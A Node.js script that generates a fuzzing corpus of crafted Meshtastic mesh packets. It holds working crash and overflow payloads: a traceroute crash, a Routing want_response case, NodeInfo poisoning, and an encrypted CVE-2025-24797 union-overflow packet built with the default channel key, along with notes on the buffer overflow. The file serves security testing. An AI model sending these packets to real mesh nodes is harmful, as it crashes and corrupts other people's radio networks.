// Attack-corpus generator for the meshtastic router fuzzer.
// Each entry = a serialized meshtastic.MeshPacket (what the fuzzer feeds the
// Router). Usage: node gen_attack_corpus.mjs [outdir]   (default /tmp/corpus)
import { writeFileSync, mkdirSync } from "node:fs";
import { createCipheriv } from "node:crypto";
import { join } from "node:path";
import { createRequire } from "node:module";
import { fileURLToPath } from "node:url";
import { dirname, join as pjoin, resolve } from "node:path";
import { readFileSync } from "node:fs";

const here = dirname(fileURLToPath(import.meta.url));
const web = resolve(here, "../web");
const require = createRequire(pjoin(web, "package.json"));
const protobuf = require("protobufjs/light.js");
const descriptor = JSON.parse(readFileSync(pjoin(web, "src/generated/meshtastic.json"), "utf8"));

const root = protobuf.Root.fromJSON(descriptor);
const MeshPacket = root.lookupType("meshtastic.MeshPacket");
const Routing = root.lookupType("meshtastic.Routing");
const User = root.lookupType("meshtastic.User");

const out = process.argv[2] || "/tmp/corpus";
mkdirSync(out, { recursive: true });

const BROADCAST = 0xffffffff;
const VICTIM = 0xdeadbeef; // "a real node" stand-in
const UNKNOWN = 0x80000001; // unknown source id

const cases = {
  // 1) trkill — the C6 traceroute crash: empty RouteDiscovery, want_response,
  //    from an unknown source. (Data encodes to 08 46 18 01.)
  "attack-trkill": {
    to: VICTIM, from: UNKNOWN, id: 1,
    decoded: { portnum: 70, want_response: true, payload: new Uint8Array(0) },
  },
  // 2) GHSA-4q84-546j-3mf5 — Routing error + want_response, broadcast.
  "attack-routing-wantresp": {
    to: BROADCAST, from: UNKNOWN, id: 2,
    decoded: {
      portnum: 5, // ROUTING_APP
      want_response: true,
      payload: Routing.encode(Routing.create({ error_reason: 8 /* NO_RESPONSE */ })).finish(),
    },
  },
  // 3) Node Blast shape — NodeInfo with a foreign MAC (poisoning primitive;
  //    must NOT crash, control case for the User path).
  "attack-nodeblast": {
    to: BROADCAST, from: UNKNOWN, id: 3,
    decoded: {
      portnum: 4, // NODEINFO_APP
      payload: User.encode(User.create({
        id: "!80000001", long_name: "Never gonna give you up", short_name: "RICK",
        macaddr: new Uint8Array([0x02, 0x42, 0x01, 0x00, 0x00, 0x01]), hw_model: 43,
      })).finish(),
    },
  },
  // 4) control — plain text, must never crash.
  "control-text": {
    to: BROADCAST, from: UNKNOWN, id: 4,
    decoded: { portnum: 1, payload: new TextEncoder().encode("hello mesh") },
  },
  // 5) control — our own id as from (self NodeInfo; the forced-renumber path).
  "control-self-nodeinfo": {
    to: BROADCAST, from: 0x12345678, id: 5,
    decoded: {
      portnum: 4,
      payload: User.encode(User.create({
        id: "!12345678", long_name: "selfish", short_name: "SELF",
        macaddr: new Uint8Array([0xaa, 0xbb, 0xcc, 0xdd, 0xee, 0xff]), hw_model: 43,
      })).finish(),
    },
  },
};

for (const [name, obj] of Object.entries(cases)) {
  const bytes = MeshPacket.encode(MeshPacket.create(obj)).finish();
  writeFileSync(join(out, name + ".bin"), bytes);
  console.log(name, bytes.length, "B");
}

// 6) CVE-2025-24797 — the union overflow. ENCRYPTED variant: decrypts fine with
// the default LongFast key, then pb_decode writes Data.portnum into the union
// (overlapping encrypted.size) and FAILS on the stray 0xFF. which_payload_variant
// stays encrypted_tag -> rebroadcast memcpy(radioBuffer.payload, bytes, 10320)
// into a 240-byte buffer. Vulnerable: fw < 2.6.2 (fixed by dc100e4d3).
// Plaintext = Data{portnum=10320} (08 90 51) + 0xFF; one AES block, so CTR
// counter-width differences don't matter. Nonce = id(u64 LE)‖from(u32 LE).
{
  const from = UNKNOWN, id = 0x1000;
  const key = Buffer.from("d4f1bb3a20290759f0bcffabcf4e6901", "hex"); // defaultpsk (idx 1)
  const nonce = Buffer.alloc(16);
  nonce.writeBigUInt64LE(BigInt(id), 0);
  nonce.writeUInt32LE(from >>> 0, 8);
  const plain = Buffer.from([0x08, 0x90, 0x51, 0xff]); // portnum=10320, stray byte
  const ct = createCipheriv("aes-128-ctr", key, nonce).update(plain);
  const bytes = MeshPacket.encode(MeshPacket.create({
    to: BROADCAST, from, id, channel: 8, hop_limit: 3, hop_start: 3, encrypted: ct,
  })).finish();
  writeFileSync(join(out, "attack-union-overflow.bin"), bytes);
  console.log("attack-union-overflow", bytes.length, "B");
}
